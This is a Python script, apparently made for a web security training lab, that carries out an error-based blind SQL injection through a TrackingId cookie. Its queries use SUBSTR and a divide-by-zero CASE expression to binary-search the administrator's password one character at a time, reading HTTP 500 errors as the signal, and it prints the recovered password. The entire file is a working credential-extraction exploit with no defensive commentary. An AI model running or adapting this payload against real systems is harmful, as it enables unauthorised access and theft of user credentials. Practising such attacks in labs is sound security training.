import requests  
  
url = input("Enter lab URL: ")  
tracking_id = input("Enter TrackingId: ")  
session_id = input("Enter session cookie: ")  
  
chars = "0123456789abcdefghijklmnopqrstuvwxyz"  
  
  
def check_end(position):  
    end_tracking_id = (  
        tracking_id  
        + f"' AND (SELECT CASE WHEN "  
          f"(username = 'administrator' AND SUBSTR(password, {position}, 1) IS NULL) "  
          f"THEN TO_CHAR(1/0) ELSE 'a' END "  
          f"FROM users WHERE username = 'administrator')='a"  
    )  
  
    cookies = {  
        "TrackingId": end_tracking_id,  
        "session": session_id  
    }  
  
    response = requests.get(url, cookies=cookies, timeout=10)  
  
    print(  
        "End check — position:", position,  
        "Status:", response.status_code  
    )  
  
    return response.status_code == 500  
  
  
def find_character(position):  
    low = 0  
    high = len(chars)-1  
  
    while low < high:  
  
        mid = (low + high) // 2  
  
        newtracking_id = (  
            tracking_id  
            + f"' AND (SELECT CASE WHEN "  
              f"(username = 'administrator' AND SUBSTR(password, {position}, 1) <= '{chars[mid]}') "  
              f"THEN TO_CHAR(1/0) ELSE 'a' END "  
              f"FROM users WHERE username = 'administrator')='a"  
        )  
  
        cookies = {  
            "TrackingId": newtracking_id,  
            "session": session_id  
        }  
  
        print(  
            "Testing position:", position,  
            "character:", chars[mid]  
        )  
  
        response = requests.get(url, cookies=cookies, timeout=10)  
  
        print("Status:", response.status_code)  
  
        if response.status_code == 500:  
            high = mid   
        else:  
            low = mid + 1  
  
    return chars[low]  
  
  
password = ""  
i = 1  
  
while True:  
  
    # Check whether the password has ended  
    if check_end(i):  
        print("Password ended at position", i - 1)  
        break  
  
    # Find the character at this position  
    char = find_character(i)  
  
    password += char  
    print("Found:", char)  
  
    i += 1  
  
print("Password:", password)
